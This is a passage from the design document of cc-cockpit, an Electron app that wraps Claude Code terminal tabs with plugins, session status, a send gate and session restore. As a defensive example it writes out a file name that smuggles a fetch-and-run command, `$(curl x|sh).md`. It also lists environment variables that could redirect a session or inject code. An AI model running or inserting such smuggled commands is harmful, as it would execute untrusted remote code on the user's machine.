# cc-cockpit — design

Status: agreed in brainstorm, 2026-10-29. Source of truth for the phase-1 implementation plan.

## 1. What cc-cockpit is

A desktop app (Electron) that wraps Claude Code terminal sessions and adds a cockpit around them:

1. **Terminal**: tabs running `claude` (or a shell) in the central zone, with the ability to send
   text into a running Claude session safely.
2. **Claude status**: core tracks every in-app Claude session (working, waiting, needs
   permission, changed files) across all windows, with a status dot on each tab; the views of
   them (the Sessions panel, the other windows' strip) are the bundled `cockpit.sessions` plugin's.
3. **Plugins**: everything source-specific (Jira, Gmail, calendar, Forgejo, file tree, editor…)
   is an externally installed plugin that brings its own data, panels, settings and triage.

**Project = folder; one window holds one project.** Settings, enabled plugins and layout belong
to the project.

### What belongs in core

**Core is the foundation for plugins plus the base functions every user needs without any
plugin.** A feature is core only if at least one holds:

1. everyone needs it with no plugin installed (projects and windows, terminal tabs, Claude in a
   tab with status, send gate, hooks and resume, themes, keys, settings, the `ccc` CLI);
2. only main can do it safely (PTYs, checking which window or host asks, the OS keychain, typing
   into a Claude session);
3. it connects parties that cannot reach each other directly (plugins ↔ Claude sessions,
   plugins ↔ their panels, the outside world ↔ the app through `ccc` and hooks, plugin ↔
   plugin through `ctx.services`).

Everything else is a plugin, even if every user installs it. Named accounts fail all three, so
they left core (removed in 2026-10); what stays is what only main can do: `ctx.secrets`, the
secret settings field and the optional `ctx.oauth` helper (§6). The Claude status *view* (the
Sessions panel, the other windows' strip in the top bar) fails them too and left the renderer in
0.10 for the bundled `cockpit.sessions` plugin; the session registry, hooks, status, the send gate,
the title reader, gist, keep awake, restore and the tab strip's dots stay (§3).

### Phase 1 scope

In: projects and windows, zones and panel moving, terminal tabs, Claude status (tab dots, top
strip and Sessions panel, since 0.10 the bundled `cockpit.sessions` plugin's; notes/steps), overlay stack, plugin host and API, plugin secrets and
sign-in helpers (`ctx.secrets`, secret settings field, `ctx.oauth`), settings, themes, commands
and keybindings, CLI, the `hello` reference plugin.
Clicking a changed file opens the bundled reviewer (`cockpit.reviewer`, §5 "Bundled plugins"); with it off, `git diff` in a
terminal overlay.

Out (later, each real plugin in its own design session): every real data plugin, editor and
file tree, drag-and-drop of panels, a plugin registry server (the marketplace is a static index, see §5), binary
downloads, Windows builds, sessions that outlive the app.

### Decisions log

| Question | Decision |
|---|---|
| Sessions on quit/crash | They die; on start each Claude tab reopens with `claude --resume <id>` |
| Which Claude sessions are tracked | Only the app's own tabs, across all project windows |
| Plugin trust/runtime | VS Code model: backend in a Node plugin host, panels in sandboxed iframes |
| Plugins vs projects | Plugins are app-wide; each project enables plugins. No named accounts: a plugin brings its own sign-in (§6) |
| Project settings storage | App data dir, keyed by folder path (repos stay clean) |
| Panel placement | Manifest default zone; zone menu (header "…" or icon right-click) to move/hide; saved per project |
| Overlay | Stack over the whole window; Esc pops the top one (not a terminal one: Esc is its program's) |
| Plugin install | Git URL pinned to a tag, a linked local folder (dev), or the Marketplace: a static index file in a git repo, no registry server (§5, Marketplace) |
| Phase-1 plugin API | UI + background, settings + secrets, session access, commands/keys/themes |
| Data model | **Silos**: each plugin owns its data and triage. No core item store. Services (below) let plugins of one project call each other, so a plugin can read from several others without a shared store |
| Process layout | One plugin host per project window (option A) |
| Shell UI | React |
| Plugin CLI commands | Flat top-level names (`ccc browser open …`); a name taken by core or another plugin refuses the install, link or update (§5, §6) |
| Claude skills | Stay in the app data dir (`<data>/claude-plugins/`), loaded only into Claude sessions the app starts (`--plugin-dir`); nothing is written to `~/.claude` (§5 Skills) |
| Embedded web view | A core primitive (only main may create a `WebContentsView`): the `webview` panel kind plus `ctx.webview`; the browser plugin is built on it (§5 Web view) |
| Plugin services | A plugin declares `services.provides` / `uses` (name + whole-number major) and calls others through `ctx.services` (§5 "Plugin services"): addressing by service name, two providers allowed with a per-project pick, a missing provider does not block enabling (calls throw, the Plugins page warns), calls and events both in scope |
| Browser scope | Foundation plus a minimal built-in browser; a full one (tabs, history, devtools) gets its own design session |
| "Install Claude skill" button | Dropped: with `--plugin-dir` it would only matter for Claude sessions started outside the app, which the Claude-operable foundation does not target |

## 2. Processes and responsibilities

```
main (Electron)
 ├─ windows: one per project (folder), plus a project picker when none is open or on request
 ├─ PTYs: node-pty per terminal tab (owned here, never in a renderer)
 ├─ session registry: tab → {project, cwd, claude session id, status, files}
 ├─ app store: app settings, project settings (keyed by path), installed plugins
 ├─ secrets: per-plugin encrypted store in the OS keychain (safeStorage)
 ├─ CLI socket: <data>/app.sock (Unix socket / named pipe on Windows)
 │
 ├─ window "my-project" (renderer)
 │    ├─ shell UI: zones, icon strips, tabs, overlay stack, top strip
 │    ├─ xterm.js per tab ⇄ IPC ⇄ its PTY in main
 │    └─ panel iframes (sandboxed) ⇄ MessagePort ⇄ plugin host
 └─ plugin host "my-project" (utilityProcess)
      └─ plugins enabled in my-project: activate(ctx) with my-project's settings and its plugins' secrets
```

- **main is the only authority.** Renderers and plugin hosts ask; main knows which window or
  host is asking and acts only within that project. A plugin can see only its own window's tabs.
  This is enforced by main, never by trusting an id the plugin passes.
- **Trust boundary, honestly stated.** Plugins have full Node access (like VS Code extensions),
  so per-window hosts protect against mistakes (bugs, mixed-up state, crashes), not against a
  malicious plugin. Installing a plugin means trusting its author. The CLI socket requires a
  per-tab token so nothing poses as a session by accident. There are two kinds, decided by main's
  own lookup and never by anything the CLI sends: a Claude tab's **session token** is good for
  everything (hooks, `session note`/`steps`), and a shell tab's, a command tab's or a terminal
  overlay's **window token** only selects that window's project, as `--project <path>` would,
  for the window-level commands (§6); every command that needs a Claude session refuses it. A
  window token grants nothing `--project` does not already grant any local process; it only spares
  naming the folder and keeps naming the right window after the shell cd's elsewhere. Main mints
  each token at spawn and revokes it when the tab (or overlay) closes; Restart mints a fresh one.
- **Renderer** runs with `contextIsolation` and a minimal preload.
- **No daemon.** Quitting ends everything. On launch main reopens the last projects' windows;
  each window reopens its tabs and starts its plugin host.
- **The CLI** talks to main over the socket. If the app is not running it exits 0 silently:
  a Claude hook must never fail a session.

## 3. Terminal tabs and Claude sessions

Rooms (messages and shared docs between Claude tabs, delivered by pull): `docs/design-rooms.md`.

**Tabs** (central zone): a Claude tab (main spawns `claude` in a PTY, `cwd` = project folder or a
subfolder), a shell tab (`$SHELL -l`), a command tab (below), or a plugin's page tab (no process; §4 "Page tabs"). GUI apps on macOS do not get the
shell's PATH, so main reads the environment from `$SHELL -l -i` once at startup and uses it for
every PTY.

**Custom commands.** The [+] menu lists Claude and Shell, then the user's own entries: the
app-wide ones (Settings › General › Commands in the new-tab menu; `app.json` › `tabCommands`), then this
project's (Settings › This project; the project record's `tabCommands`), a separator before each
group. An entry is a label (1-60 characters, one line) and a command line (1-4096 characters, no
NUL), at most 50 per level: `lazygit`, `npm run dev`, `docker compose logs -f | grep api`.
Picking one opens a tab titled by the label that runs the command **in the user's login shell**,
as if typed into a terminal: `$SHELL -l -i -c <command>` (the flags of the login-env capture, so
.zshrc aliases and functions work), with the same env and PATH as every tab, in the project
folder. The shell parsing the command is deliberate and is not the argv-only rule's concern: the
text is the user's own setting, never renderer, plugin or hook input, and it still travels as one
argv element. Main is the authority: the renderer's `tabs.create` names the entry by level and id
and main looks the command up in its own settings (unknown id: refused); a command or label in
the payload is never read. Ids are minted by main; a saved list may keep only ids its level already has. A damaged
settings file costs its bad entries (dropped on read), not the menu; saving refuses an invalid
list as a whole. The tab keeps its own copy of label and command: editing or deleting the entry
later does not change an open tab, its Restart, or its restore. A command tab is like a shell tab
otherwise: a window token, not a session token (§2: `ccc browser open …` after `npm run dev &`
reaches the window without `--project`; `hook` and `session note`/`steps` are refused), not in
the session registry, the status strip, `ccc sessions` or plugin `sessions` events; Exit (below) applies as to any tab: a clean
exit closes it, a failure keeps "exited (code N): Restart · Close", and Restart runs its command
again.

*Plugin command tabs.* A plugin opens a command tab with `ctx.sessions.openCommand({ argv, cwd, title,
focus })` (the Files plugin's "Open with" rules): the argv runs **directly, with no shell** (1-64
strings of 1-4096 characters, no NUL; `argv[0]` found on the same PATH, with the same env and window
token as every tab), the cwd realpath'd inside the project folder, the title a label (1-60
characters, one line; default the last path part of `argv[0]`). The tab keeps the plugin's id (and
its manifest name) and its tooltip says "Opened by Files (cockpit.files)", the bare id when the name
is not known; that marker is display only, never an authority. Why a plugin may: it can already run
anything through `ctx.exec` and terminal overlays, so a tab adds no power, only a place the person can
see; and a command the person wrote in a plugin's settings (an "Open with" rule) is their choice, as
an entry of this menu is. What is kept: no shell between the plugin and the process (substituting a
file name is the plugin's job, as one whole argv element, so a repo file named `$(curl x|sh).md` is
only ever a name; a pipe passes it as a positional argument, `sh -c 'glow "$1" | less -R' sh <file>`),
the marker, the project and window taken from the plugin's host (never from the request), and the
5-a-minute budget `open` and `openShell` share. Saved with `argv` and `openedBy` instead of
`command` (a record with both is dropped, and never falls back to a shell line), restored not
started like any command tab, and dropped at restore once its plugin is uninstalled or revoked by a
marketplace with authority over it: a revoked plugin's argv must not wait one Restart click away.

*Open as overlay.* Each entry also says where it opens: Tab (the default) or Overlay (a select per
entry in both editors; stored as `open: "overlay"` and only then: an absent or damaged value is a
tab, so files from before the field keep opening tabs). An overlay entry (`lazygit`, `yazi`)
opens a terminal overlay (§4 Overlay stack) in the window it was picked in, titled by the label:
the same `$SHELL -l -i -c <command>` argv, project folder and env as its tab would get (the
overlays' env is the login env with the overlay's own window token for the window it is shown
in, and no `APP_TAB_ID`; the token dies with the overlay). It
closes when the program exits, whatever the code (nothing is shown for a failure: the program's
own screen was the place for that), or on Cmd+Shift+W / ✕; Esc goes to the program like in every
terminal overlay. Nothing about it is saved or restored, and it has no Restart. Main decides tab
vs overlay from its own entry when `tabs.create` arrives (the menu's mark is only a hint; a
stale menu or a forged request cannot pick), and answers `null` instead of a tab for an overlay.
A program that cannot start fails the click like a tab's would (OverlayManager.start throws
before anything is on the stack). Every [+] menu row starts with an icon for where it opens: a
tab (Claude, Shell and tab entries) or two stacked panes (overlay entries); the chord stays at
the right edge. Two picks open two overlays, stacked; in practice
the second pick waits, since the menu and every non-overlay chord are inert while an overlay is
up. Plugins still cannot start entries.

*Keys for entries.* Every entry is also a command of the key table:
`tab.newCommand.app.<entryId>` / `tab.newCommand.project.<entryId>`, titled "New tab: <label>"
("Overlay: <label>" for an overlay entry; the id is the same either way, so switching keeps the
chord).
An app-wide entry's command exists in every project window, a project entry's only in that
project's (like a plugin's commands). None has a default chord: the user binds one in the
keybinding list (Settings › Keybindings) like any command, with the same overrides
(`app.json` › `keyOverrides`, keyed by the command id, so a rename keeps the chord), conflict
warnings, Unbind and Reset. The [+] menu shows an entry's chord next to its label, and the
palette lists the entries. The chord opens the tab the menu's way, by level and id (main looks
the command up); like every chord it does nothing while the settings screen, an overlay, the
palette or the close dialog is up. Saving a level's list sends the new key table to the windows
that see that level (all for app-wide, the project's for a project entry), so an added entry is
bindable at once and a removed one's chord stops firing. The removed entry's override stays in
`app.json`, ignored like any override for an unknown command (an id from a hand-edited file may
be shared by two projects' entries, so it is not pruned).

**Exit.** A tab whose process ends normally closes, exactly as if the user clicked Close; what
"normally" means depends on the kind. A Claude tab (`/exit`, Ctrl+D) and a command tab (`lazygit`
quit with q) close only on exit code 0 with no signal: a crashed `npm run dev` keeps its output
visible. A terminal (shell) tab closes on any exit code, because a shell's exit code is the status
of the user's last command, not whether the shell ended normally (zsh leaves `$?` = 1 at the first
prompt when the rc files end on a failing command, and `exit` after Ctrl+C returns 130). It keeps
its banner only when killed by a signal or when it exited within 1 s of its spawn
(`SHELL_MIN_LIFE_MS`, counted per process, so Restart resets it): a broken `$SHELL` or an rc file
that dies must not vanish silently. Main decides and tells
the window (`tabs.removed`); the session leaves the status strip, `ccc sessions` and plugin
`sessions` events; a Claude tab's record (and its session id) leaves the restore record. Any other
exit (by the rules above) keeps the tab with "exited (code N): Restart · Close",
so a failure stays visible. Exceptions that never close: a Claude tab started with `--resume`
that has not reported its SessionStart yet, or whose resume failed (its saved id must survive
until a fresh process replaces it), and tabs that end because the app is quitting (they restore
next launch). The last tab closing leaves the window open and empty. The app setting "When a
tab's process exits" (Settings › General › Tabs; `app.json` › `tabExit`) switches between
this (`close-clean`, the default) and `keep`: every exited tab stays with its banner. It is read
at each exit, so a change applies to open tabs. Terminal overlays are not tabs: they close when
their program ends, whatever the code.

**Close.** A tab the user closes while its process is still running asks first: "Close
“<tab>”?", with a Claude tab's status ("Claude is working in this tab"), Cancel focused (Enter alone
keeps the tab), Close, and a "Don't ask again" box that, with Close, turns the setting off. Every
close the user starts goes through the same check: the tab's ×, the tab menu's Close, Close Tab by
key (Cmd+W) or from the palette, and the exited banner's Close (which never asks: its process
ended). There is no middle-click close.
A tab that has exited, and a restored command tab that is not started, close at once. Closes that
are not a user's click never ask: a clean exit (§3 Exit), a plugin or main closing a tab, a
project window closing, the app quitting (the last two kill running tabs without a question; out of
scope for now). The question is a modal of the renderer (`CloseTabDialog`): the strip and the
zones under it are inert and the key handler runs no command while it is up, so no key typed there
can reach a terminal; Esc and a click outside cancel; an overlay opening dismisses it as a Cancel,
and so does its tab going meanwhile. The app setting "Ask before closing a tab that is still
running" (Settings › General › Tabs; `app.json` › `confirmTabClose`, default on; only `false`
turns it off) is read from main at each close (`settings.confirmTabClose`), so a change made in one
window applies to the next close in every window.
The × sits after the tab's label (status dot, name, queued chip, then ×) or, with "Close button
position: Left" (Settings › Appearance › Tabs; `app.json` › `tabCloseSide`, `'right'`
by default; anything but `'left'` reads as right), before it. It moves in the DOM, not by CSS
order, so keyboard focus follows what is drawn. An overlay's header ✕ follows the same setting
(before or after its title), so it sits where the hand already goes for a tab's ×.

**First tab.** A project window that opens with nothing to bring back (from the picker, `ccc
open`, File › Open Folder, the command line) gets one Claude tab in the project folder, started by
main exactly as "New tab › Claude" would. Eligibility is fixed when the window opens: a window
with a queued restore plan, or whose saved record still holds tabs (a project whose folder was
missing at launch), is never given one, even when every restored tab fails to start; a fresh tab
there would be one nobody asked for, and for the saved record it would overwrite the session ids
waiting in it. The tab starts when the window's renderer first attaches, after its restore has
resolved and the login env is known (as restored tabs do, so no early output is lost), and only if
the project has no live tab at that moment: a tab a plugin opened during startup wins. It fires at
most once per window open; a page reload or the last tab closing later (by hand or by a clean
exit) never brings one back. A missing `claude` gives the usual exited banner. The app setting
"Open a Claude tab when a project opens with no tabs" (Settings › General › Tabs; `app.json`
› `claudeTabOnOpen`, default on; only `false` turns it off) is read at that attach.

**Wiring.** Main launches `claude --settings <app>/hooks.json` with `APP_TAB_ID` and
`APP_TAB_TOKEN` in the environment. The hooks run `<app> hook <event>`, which forwards the hook's
stdin JSON plus the token to main over the socket. The user's global Claude settings are never
touched; Claude outside the app is never seen.

**Status per tab**, from hook events:

| Event | Status |
|---|---|
| `SessionStart` | waiting for `source` startup, resume or clear (Claude is at its prompt: the trust and MCP-approval dialogs come before the hook, checked in claude 2.1.318; text is held for a one-second settle window, then the queue head goes in); idle for any other source (a working tab stays working when `source` is `compact`: auto-compaction mid-turn); `session_id` stored for `--resume` |
| `UserPromptSubmit`, `PreToolUse` | working (current tool shown) |
| `PreToolUse` of a dialog tool (AskUserQuestion, ExitPlanMode) | needs permission, shown as "needs you · question" / "needs you · plan approval" |
| `Notification` (permission) | needs permission |
| Enter or a digit typed into a needs-permission tab | working (the dialog was answered); not for a dialog tool |
| `PostToolUse` | working (a dialog tool's: the dialog was answered, its tool name cleared) |
| `Stop`, `Notification` (idle) | waiting for input (a `Stop` main answered with a room block stays `working`: the turn goes on, see `design-rooms.md` §2) |
| `SessionEnd` / PTY exit | ended |

`PostToolUse` for Edit / Write / MultiEdit / NotebookEdit adds `file_path` to the tab's
changed-files list; it is also registered for the dialog tools, whose PostToolUse is the one sign
that their dialog was answered.

*Dialog tools* (`DIALOG_TOOLS`, `shared/hooks.ts`) are the tools whose call is a dialog the user
answers: AskUserQuestion (a question with options) and ExitPlanMode (plan approval). Claude is
blocked on the user from their `PreToolUse` on, and no Notification comes for them, so that hook
puts the tab in *needs permission* at once: the strip sorts it first and tints it, the send gate
holds text (its Enter would pick an option). The status stays `needs-permission` for plugins and
`ccc sessions` (with the tool naming the dialog); only the renderer's wording differs. An answer
key does not take a tab out of a dialog tool (several questions take one Enter each); the tool's
`PostToolUse` or any later hook does. The list is the terminal CLI's tools that declare
`requiresUserInteraction` (claude 2.1.316); EnterPlanMode asks through the ordinary permission
flow. A background subagent's tool hook while the dialog is up moves the tab to working: wrong
on screen, still not sendable.

**Sending text into a session** — the core safety rule:

- Allowed only while the status is *waiting for input*.
- Sent as a bracketed paste (`ESC[200~ … ESC[201~`) followed by Enter, so multi-line text
  arrives as one message.
- If busy, the text is queued and shown as a "queued" chip on the tab; delivered on the next
  `Stop` (or, for a tab still starting, when the settle window after its SessionStart ends),
  cancellable from the chip.
- Never sent while *needs permission*: a keystroke must never answer a permission prompt, a
  question or a plan approval.

**Claude status UI.** Core keeps what only main can do or every tab needs: the session registry,
hooks, status, the send gate and queue, the title reader, gist, restore, and the tab strip with its
status dots. The views of the sessions are the bundled **`cockpit.sessions`** plugin's (§5 "Bundled
plugins", design-next §4), built on the public API only:

- each Claude tab shows a status dot where shell and command tabs show a glyph of their kind;
  a *working* dot pulses (a slow ring), off under `prefers-reduced-motion` (core);
- the **top bar** (§4 Window chrome) is the project's name and folder, the app slot
  `sessions-strip`, a "+" ("Open project…", the project picker, so the bar is shown even with no
  Claude tab anywhere) and a gear (the `app.openSettings` toggle). `cockpit.sessions` draws the
  slot: the Claude tabs of the *other* windows (project · status · tool), the ones needing you
  first and tinted, a dot in each project's colour, a click through `ctx.sessions.focus` (that
  window raised at the tab). It reads them with `ctx.sessions.list({ scope: 'all' })`, which needs
  its `"access": { "sessions": "all-windows" }` declaration and carries status, tool, title, name
  and the project only. A window's own session snapshot (`sessions.snapshot`) holds its own tabs
  and nothing else. With no other window's session the page draws nothing; with no provider (the
  plugin off, or the pick "None") the bar is the name, the "+" and the gear. The frame takes room
  only once main handed its page a port, so a provider that stopped in between leaves no gap;
- the **Sessions panel** (`cockpit.sessions/sessions`, default zone left): a card per Claude tab of
  the window with name or title, gist or last prompt (main takes Claude's paste wrappers,
  `<pasted_content id="…">` and its closer, out of the hook's prompt before storing it, keeping the
  pasted text, so every consumer gets the text the user saw: `main/sessions/paste-wrappers.ts`),
  status, notes, steps done (a count over a small bar) and changed files under an "N changed files"
  caption; a card click selects the tab (`ctx.sessions.focus`), a file click goes through
  `ctx.sessions.openFile` (main checks the file is one it recorded for the tab and routes it: the
  `@open-file` pick, else the built-in viewer). Its header meta counts the window's sessions ("2 in
  this window"). A layout stored before 0.10 holds the old core key `core/sessions`: it is read as
  `cockpit.sessions/sessions` in the same zone, order, open state and size
  (`RENAMED_PANEL_KEYS`, `shared/layout.ts`).
- **Sessions API additions (0.11)**: `ctx.sessions.open` takes `model` (`haiku`, `sonnet`, `opus`, `fable`) and `effort` (`low`..`max`),
  closed lists in `shared/session-options.ts` checked in the host and again in main, passed as `--model` / `--effort` before
  the prompt on a fresh tab only (never a resumed one). `SessionInfo.typed` is set by main on the first renderer input chunk
  that is the person's (`main/sessions/terminal-reports.ts`: focus, mouse, cursor, device-attribute, DECRPM, OSC and DCS
  replies alone do not count; keys, a paste, a wheel scroll as arrows do). Only the `tabs.input` handler sets it, so a gate
  delivery never does. It survives a restart of the same tab and is not persisted.
- **Session env**: `ctx.sessions.open` and `ctx.rooms.open` take `env`, environment variables from a closed allowlist with
  closed values (`SESSION_ENV` in `shared/session-options.ts`; adding one is one entry with its reason). Today:
  `CLAUDE_CODE_EXPERIMENTAL_CODE_MODE: '1'`. A tab can be talked into running a plugin command that opens tabs, so `env` is
  untrusted: a free one could redirect the session (`ANTHROPIC_BASE_URL`, proxies) or run code (`PATH`, `NODE_OPTIONS`,
  `LD_PRELOAD`). A plain object of at most 8 own keys, all on the list with an allowed value, else the whole open is refused
  before the open budget is spent; checked in the host, in `HostApi.openClaude` and again in `TabManager.create`. The
  variables go over the login env and under the app's own (`buildPtyEnv` `extra`: a name the app sets, `CC_COCKPIT_*`,
  `APP_TAB_*`, `PATH`, `TERM`, is refused at load and at spawn). Unlike `--model` / `--effort` the tab keeps its env
  (`TabInfo.env`, `TabRecord.env`): every restart, resume and restore spawns with it, since a Code Mode session resumes
  only with Code Mode on; a saved entry no longer on the list is dropped and logged on load, never applied. The open's
  answer lists the names applied (`env`), only when `env` was given, so a plugin can tell an older app that ignored it.
  Not shown in the tab's tooltip (it shows no model or effort either). `openShell` and `openCommand` take no env.
- **Replacing it**: another plugin provides `sessions-strip` and appears in its pick; the panel is
  replaced by turning `cockpit.sessions` off (project or app-wide) and enabling one's own. With
  neither there is no strip and no Sessions panel; the tab dots, `ccc sessions` and notifications
  work as ever.
- **Prompt cleaning.** Claude Code delivers its own input as user turns (`<system-reminder>`,
  `<task-notification>`, `<agent-message>`, `<bash-input>`/`<bash-stdout>`, `<command-name>`/
  `<command-args>`, `<local-command-stdout>`, …), and UserPromptSubmit reports them as the prompt.
  Main cuts those blocks out before the paste unwrap (`main/sessions/harness-markup.ts`, known tag
  names only, closed blocks only, linear time): a turn of nothing else keeps the previous
  `lastPrompt`, a slash command reads `/name args`, a `!` command `! command`.
- **Session name.** Main reads OSC 0/2 (the terminal title) from each Claude tab's PTY output as it
  flushes (`main/sessions/terminal-title.ts`, across chunk boundaries, bounded, other OSC numbers
  skipped). Claude Code sets `✳ <topic>` with an animated status glyph (`◐`/`◑` while working) and
  plain `Claude Code` before a topic exists; main strips the glyph and control characters, ignores
  the generic and the empty title (the reset at exit), and stores `title` on the entry only when it
  changes, so the spinner never causes a broadcast. The tab strip and the Sessions panel show it in
  place of "Claude · folder" / "Claude N"; plugins get it in `SessionInfo.title`, and a plugin with
  the `access` declaration in `SessionSummary.title` for other windows' tabs.
- **Active tab.** The renderer reports its tab pane's selection (`tabs.selected`, on every change of
  `activeId`); main keeps it per project only when the id is one of the sender's project's tabs
  (`SessionRegistry.setActive`, cleared when the window closes) and plugins get `SessionInfo.active:
  true` on that tab, absent elsewhere and on every tab while a shell tab is selected. A change is
  reported for the tabs that gained and lost it, so it reaches `ctx.sessions.onChange` through the
  usual throttle. It is the selection only, not window focus.
- **Changed files per session** (`cockpit.sessions`' app setting `filesShown`, Settings › Plugins ›
  Sessions, a whole number 1–500, default 10): the Sessions panel lists that many of a card's
  changed files and puts the rest behind Show all (N more) / Hide (N); the open/closed choice is the
  card's own state, not stored. It was the core `app.json` › `sessionFilesShown` until 0.10: main
  copies a valid value into the plugin's setting once at start and drops the old key
  (`main/settings/sessions-migration.ts`).
- **Session gist** (Settings › General › Claude sessions; `app.json` › `sessionGist`, off
  unless exactly `true`): after a turn ends (entry
  moves into *waiting*) and the tab's last five cleaned prompts changed since its last run, main
  runs `claude -p --model haiku --safe-mode --strict-mcp-config --no-session-persistence
  --disable-slash-commands --tools ""` with the prompts (at most 4000 characters, newest kept) on
  stdin, in the OS temp folder, with the tabs' env minus every tab variable (`claude` resolves on
  the same PATH). `--safe-mode` turns off the person's hooks, MCP servers, CLAUDE.md and plugins
  but keeps their login (`--bare` would not). Bounded: 60 s timeout (SIGKILL to the group), one run
  per tab, at least 60 s between a tab's runs (later turns coalesce), two at once app-wide;
  failures logged, never shown. The first output line is the entry's `gist`, shown under the name
  in place of the last prompt. Off cancels runs and clears every gist
  (`main/sessions/session-gist.ts`, `gist-run.ts`).

- **Status line** (Settings › General › Claude sessions › "Rate limits from the status line";
  `app.json` › `statusLineUsage`, on unless exactly `false`): Claude Code hands the plan's rate limits
  (`rate_limits.five_hour` / `seven_day`: `used_percentage`, `resets_at`), the session's
  `cost.total_cost_usd` and `context_window.used_percentage` only to the status line command, as JSON on
  stdin; hooks and transcripts do not carry them. With the setting on, hooks.json also holds
  `"statusLine": { "type": "command", "command": "'<data>/bin/ccc' statusline" }` (only `type` and
  `command`: Claude deep-merges the settings layers, so the person's own `padding`, `refreshInterval` and
  `hideVimModeIndicator` still apply; `--settings` sits above their user, project and local settings, a
  managed one above ours). `ccc statusline` (`cli/statusline.ts`, its own small chunk, never `client.ts`)
  reads stdin (256 KiB, 1 s), forwards only those fields to main like a hook (the tab's token, the
  exported socket, fire-and-forget within 500 ms), and at the same time runs the person's own status line:
  the `statusLine` objects of `<config>/settings.json` (`$CLAUDE_CONFIG_DIR` or `~/.claude`),
  `<project>/.claude/settings.json` and `<project>/.claude/settings.local.json` merged in that order
  (`<project>` the JSON's `workspace.project_dir`, then `current_dir`, `cwd`, its own cwd), used when
  `type` is `command`. That command runs through `/bin/sh` with the same stdin, Claude's environment and
  folder, in its own process group, killed after 5 s; its stdout is printed unchanged when it exits 0,
  its stderr dropped (`CC_COCKPIT_STATUSLINE=1` in its environment makes a nested `ccc statusline` run
  none). Every failure is silent and the exit is always 0. Main (`statusline` socket command, a Claude
  tab's session token only; `main/sessions/statusline-handler.ts`) checks every field again
  (`shared/rate-limits.ts`: finite numbers, percentages clamped 0-100, `resets_at` as epoch seconds, epoch
  ms or ISO 8601 to epoch ms, a window without both fields dropped, cost 0 to 1,000,000 USD) and keeps the
  account-wide windows in memory (`RateLimitsStore`: a window a report lacks keeps its value, `updatedAt`
  is main's clock) for `ctx.sessions.rateLimits` / `onRateLimits` (every host, at most one event per 2 s,
  a refresh with the same numbers is none), and the tab's `costUsd` / `contextPercent` on its entry
  (`SessionInfo`), cleared when its process exits. Off, hooks.json is rewritten without the `statusLine`
  (tabs started after it; running ones keep theirs until a restart) and main drops reports. The top bar's
  `usage-meter` app slot draws the usage (§4).

- **Tab flags** (`shared/tab-flag.ts`): the person marks the tab they must come back to while Claude
  works in many others. A flag is `{ color, note? }` on any tab kind: `color` one of six theme tokens
  (`--cc-flag-red`, `-orange`, `-yellow`, `-green`, `-blue`, `-purple`, in both built-in themes), `note`
  a reminder of 1 to 80 characters (control, bidi and invisible characters stripped, line breaks
  folded to spaces, trimmed). Main owns it on the tab (`TabManager.setFlag` / `toggleFlag`, the only
  writers) and only the person sets it: the shell page's `tabs.flag` / `tabs.toggleFlag`, which the
  router takes from the project window's top frame only and scopes to the sender's own tabs, as every
  tab channel. No plugin path reaches it (host-api has no flag dependency; a plugin panel is a
  subframe the router refuses): a flag means "the person marked this". It is sticky until cleared,
  saved with the tab (`TabRecord.flag`, read back leniently: a damaged flag is dropped, a damaged note
  only loses the note) and survives a restart of the tab and of the app. The UI: the tab menu's Flag
  row (six swatches), Edit note… (an inline editor; on an unflagged tab it flags with the last-used
  colour) and Clear flag; the Toggle Tab Flag command (Cmd+Shift+F, Ctrl+Shift+F on Linux), which
  clears a flag or sets the last-used colour (main keeps that colour app-wide in memory, red at
  first); a 3px stripe along the tab's bottom with the note as the tooltip's first line; a flagged
  tab keeps a 150px minimum width while others shrink to 112px; flagged tabs listed first in All
  tabs, and the colour of the nearest hidden flagged tab at each faded edge of a scrolled strip (and
  a dot on the All tabs button); the colour and note in the Ctrl+Tab switcher and All tabs. When a
  flagged Claude tab becomes waiting for input while another tab is selected, its stripe pulses until
  the person selects it (a steady tint under `prefers-reduced-motion`); a tab first seen already
  waiting (a page load) does not pulse. Plugins read `SessionInfo.flag` (`{ color, note? }`,
  emitted on change like any field) and, in the scope `all` summaries, `{ color }` only: the note is
  the person's words and stays with the tab's window. `cockpit.sessions` shows a Flagged group at
  the top of the Sessions panel and the colour on its strip entries.

**Keep awake.** While any Claude tab of any window is *working*, main holds one Electron
`powerSaveBlocker` of type `prevent-app-suspension` (app setting `keepAwake`, Settings › General › Claude
sessions, on by default: absent or anything but `false` is on). `main/power/keep-awake.ts` recomputes it
from the session registry on every change and releases it a minute after the last tab stops working
(between tools a tab stays *working*; the minute covers the gaps between turns: a queued text, a quick
follow-up, a short prompt). *Needs permission* does not count: nothing runs while a prompt waits, and
counting it would keep an unattended computer up all night for a prompt nobody answers. Nor does an
interrupted turn (Esc fires no Stop, so the tab stays *working*): an `idle_prompt` Notification while
*working* leaves the status alone and sets `SessionEntry.idleAtPrompt` (dropped by the next hook but a
Notification), and a *working* tab with no hook for 30 minutes (`KEEP_AWAKE_SILENT_MS`,
`SessionRegistry.lastActivityAt`) stops counting too. Turning the
setting off releases at once; on with a tab working holds at once. The write (`settings.keepAwakeSet`) is
`adapted`: the desktop page and a server's browsers, never a desktop's browser. The blocker goes through
`PowerHolds` (`main/power/power-holds.ts`), one Electron blocker per hold, so macOS server mode's whole-run
hold (`docs/plans/20261119-server-mode-mac.md`, decision 4) and this one never release each other's;
`powerSaveBlocker` itself is only in `main/power/electron-power.ts` (grep test). What it does: an IOPM
no-idle-sleep assertion on macOS (`pmset -g assertions`), `SetThreadExecutionState` on Windows. On Linux
Electron only asks GNOME's session manager or `org.freedesktop.PowerManagement` on the session bus (nothing
on Hyprland, nothing on a server with no session bus), so when `systemd-inhibit` is on PATH at start each
hold also runs its own `systemd-inhibit --what=sleep --who=cc-cockpit --why=... --mode=block cat`
(`main/power/logind-inhibit.ts`, the only file that spawns it, grep test): a logind lock over the system
bus, held while `cat` reads a pipe from main, so it ends with main however main ends; one process per hold,
so a release ends only its own lock. A failure (spawn error, a polkit refusal outside a login session, an
early exit) is logged once and never respawned; the hold still counts. The display may still sleep; a lid
close still sleeps the computer, and so does a Sleep the person picks on macOS and Windows (on Linux logind
refuses a `block` lock's suspend request even from its own user, which is also why the idle suspend of a
Hyprland desktop, the person's own `systemctl suspend`, is held off; `block-weak` would hold off nothing).

**Restore.** Main saves each project's tabs (kind, cwd, `session_id`, order; a Claude tab's name;
any tab's flag; a command tab's own label and command); on next start Claude tabs reopen with `claude --resume <id>`, shell tabs start
fresh. Command tabs come back **not started**: a re-run of something like a deploy on app launch
would be a nasty surprise, so the tab is restored without a process (gen 0), shows "not started"
